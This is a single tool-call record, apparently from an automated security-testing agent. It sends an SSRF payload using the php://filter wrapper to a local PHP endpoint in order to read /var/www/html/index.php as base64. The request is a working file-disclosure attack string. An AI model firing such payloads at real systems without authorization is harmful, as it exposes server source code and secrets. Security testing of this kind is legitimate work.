# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, test if php://filter wrapper can read local files via SSRF","directly_call_identifier":"test_local_file_ssrf_php_wrapper","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=php://filter/convert.base64-encode/resource=/var/www/html/index.php","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

